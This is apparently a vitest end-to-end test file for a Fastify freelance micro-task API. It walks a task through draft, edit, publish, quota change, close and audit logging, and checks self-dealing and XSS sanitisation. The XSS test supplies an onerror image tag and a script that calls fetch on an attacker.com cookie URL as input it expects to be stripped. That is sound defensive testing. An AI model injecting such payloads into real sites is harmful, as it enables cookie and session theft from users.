import { describe, it, expect, beforeEach } from 'vitest';
import { FastifyInstance } from 'fastify';
import { buildApp } from '../../src/app';
import { FreelanceTask } from '../../src/domain/entities/freelance-task.entity';
import { TaskRepositoryPort } from '../../src/usecase/ports/task-repository.port';
import { TaskProgressPort, TaskProgress } from '../../src/usecase/ports/task-progress.port';
import { TaskAuditLogPort, AuditLogEntry } from '../../src/usecase/ports/task-audit-log.port';
import { AntiSelfDealingValidator } from '../../src/domain/services/anti-self-dealing.validator';
import { TaskConcurrencyConflictError, TaskNotFoundError, SelfDealingForbiddenError } from '../../src/shared/errors/task-errors';
import {
  createTestAuthConfig,
  loginTestAdmin,
  registerTestWorker,
  TestAuthSession,
} from '../helpers/auth-test.helper';

class E2EInMemoryTaskRepository implements TaskRepositoryPort {
  private tasks = new Map<string, FreelanceTask>();
  private versions = new Map<string, number>();
  public async save(task: FreelanceTask): Promise<void> {
    this.tasks.set(task.getId(), task);
    this.versions.set(task.getId(), task.getVersion());
  }
  public async findById(id: string): Promise<FreelanceTask | null> { return this.tasks.get(id) || null; }
  public async findAll(): Promise<FreelanceTask[]> { return Array.from(this.tasks.values()).reverse(); }
  public async update(task: FreelanceTask, expectedVersion: number): Promise<void> {
    const currentDbVersion = this.versions.get(task.getId());
    if (currentDbVersion === undefined) throw new TaskNotFoundError();
    if (currentDbVersion !== expectedVersion) throw new TaskConcurrencyConflictError();
    this.tasks.set(task.getId(), task);
    this.versions.set(task.getId(), task.getVersion());
  }
}

class E2EStubProgressAdapter implements TaskProgressPort {
  public progress = { approved_count: 0, in_progress_count: 0 };
  public async getProgress(_taskId: string): Promise<TaskProgress> { return { ...this.progress }; }
}

class E2EInMemoryAuditLogRepository implements TaskAuditLogPort {
  public logs: AuditLogEntry[] = [];
  public async log(entry: AuditLogEntry): Promise<void> { this.logs.push(entry); }
}

describe('End-to-End (E2E) Test: Tính năng Đăng việc / Nhiệm vụ Freelance vi mô (post-job)', () => {
  let app: FastifyInstance;
  let taskRepo: E2EInMemoryTaskRepository;
  let progressPort: E2EStubProgressAdapter;
  let auditRepo: E2EInMemoryAuditLogRepository;
  let admin: TestAuthSession;
  let worker: TestAuthSession;

  beforeEach(async () => {
    taskRepo = new E2EInMemoryTaskRepository();
    progressPort = new E2EStubProgressAdapter();
    auditRepo = new E2EInMemoryAuditLogRepository();

    app = buildApp({
      taskRepository: taskRepo,
      taskProgressPort: progressPort,
      taskAuditLogPort: auditRepo,
      authConfig: createTestAuthConfig(),
    });
    await app.ready();
    admin = await loginTestAdmin(app);
    worker = await registerTestWorker(app, 'postjobe2e');
  });

  describe('Luồng hoàn chỉnh (Complete End-to-End Lifecycle)', () => {
    it('thực hiện trọn vẹn vòng đời: Tạo Draft -> Sửa nội dung -> Xuất bản Active -> Worker xem -> Đóng ân hạn 24h -> Kiểm tra Audit Trail', async () => {
      const createRes = await app.inject({
        method: 'POST',
        url: '/api/v1/tasks',
        headers: admin.headers,
        payload: {
          title: 'Cài đặt app TikTik và tương tác 5 video',
          description: 'Tải app TikTik từ kho ứng dụng, xem 5 video bất kỳ và thả tim để hoàn thành nhiệm vụ.',
          category: 'SOCIAL_INTERACTION',
          reward_coins: 3000,
          quota: 200,
          steps: [
            { step_number: 1, instruction: 'Tải ứng dụng tại liên kết chính thức', target_url: 'https://tiktik.app/download' },
            { step_number: 2, instruction: 'Mở app và xem 5 video liên tiếp' },
          ],
          proof_requirements: [
            { proof_type: 'SCREENSHOT_IMAGE', title: 'Ảnh lịch sử xem video', description: 'Chụp lại màn hình lịch sử 5 video đã xem', is_required: true },
          ],
          execution_time_minutes: 45,
          auto_approval_days: 2,
        },
      });
      expect(createRes.statusCode).toBe(201);
      const taskId = JSON.parse(createRes.payload).data.id;

      const updateRes = await app.inject({
        method: 'PATCH',
        url: `/api/v1/tasks/${taskId}`,
        headers: admin.headers,
        payload: { expected_version: 1, description: 'Tải app TikTik, xem 5 video bất kỳ, thả tim và bình luận 1 câu tích cực.' },
      });
      expect(updateRes.statusCode).toBe(200);

      const publishRes = await app.inject({
        method: 'POST',
        url: `/api/v1/tasks/${taskId}/status`,
        headers: admin.headers,
        payload: { action: 'PUBLISH', expected_version: 2 },
      });
      expect(publishRes.statusCode).toBe(200);

      progressPort.progress = { approved_count: 50, in_progress_count: 30 };
      const workerViewRes = await app.inject({ method: 'GET', url: `/api/v1/tasks/${taskId}`, headers: worker.headers });
      expect(workerViewRes.statusCode).toBe(200);
      expect(JSON.parse(workerViewRes.payload).data.progress.remaining_slots).toBe(120);

      const expandQuotaRes = await app.inject({
        method: 'PATCH',
        url: `/api/v1/tasks/${taskId}`,
        headers: admin.headers,
        payload: { expected_version: 3, quota: 300 },
      });
      expect(expandQuotaRes.statusCode).toBe(200);

      const closeRes = await app.inject({
        method: 'POST',
        url: `/api/v1/tasks/${taskId}/status`,
        headers: admin.headers,
        payload: { action: 'CLOSE', expected_version: 4 },
      });
      expect(closeRes.statusCode).toBe(200);
      const closed = JSON.parse(closeRes.payload).data;
      const diffHours = (new Date(closed.grace_period_ends_at).getTime() - new Date(closed.closed_at).getTime()) / (1000 * 60 * 60);
      expect(diffHours).toBeCloseTo(24, 1);

      expect(auditRepo.logs.length).toBeGreaterThanOrEqual(4);
      for (const log of auditRepo.logs) {
        expect(log.adminId).toBe(admin.id);
        expect(log.taskId).toBe(taskId);
      }
    });
  });

  describe('Kiểm định an ninh và chống gian lận', () => {
    it('Anti-Self-Dealing: chặn tuyệt đối Admin tự nhận hoặc nộp bài cho task của mình', () => {
      expect(() => AntiSelfDealingValidator.validate(admin.id, admin.id)).toThrow(SelfDealingForbiddenError);
    });

    it('XSS Sanitization & HTML Escaping: loại bỏ hoàn toàn các thẻ độc hại', async () => {
      const res = await app.inject({
        method: 'POST',
        url: '/api/v1/tasks',
        headers: admin.headers,
        payload: {
          title: 'Cài đặt app <img src=x onerror=alert(1)> kiếm tiền',
          description: '<script>fetch("https://attacker.com/cookie")</script> Mô tả nhiệm vụ an toàn cho người dùng',
          category: 'APP_INSTALL',
          reward_coins: 1000,
          quota: 50,
        },
      });
      expect(res.statusCode).toBe(201);
      const data = JSON.parse(res.payload).data;
      expect(data.title).not.toContain('onerror');
      expect(data.description).not.toContain('<script>');
    });
  });
});
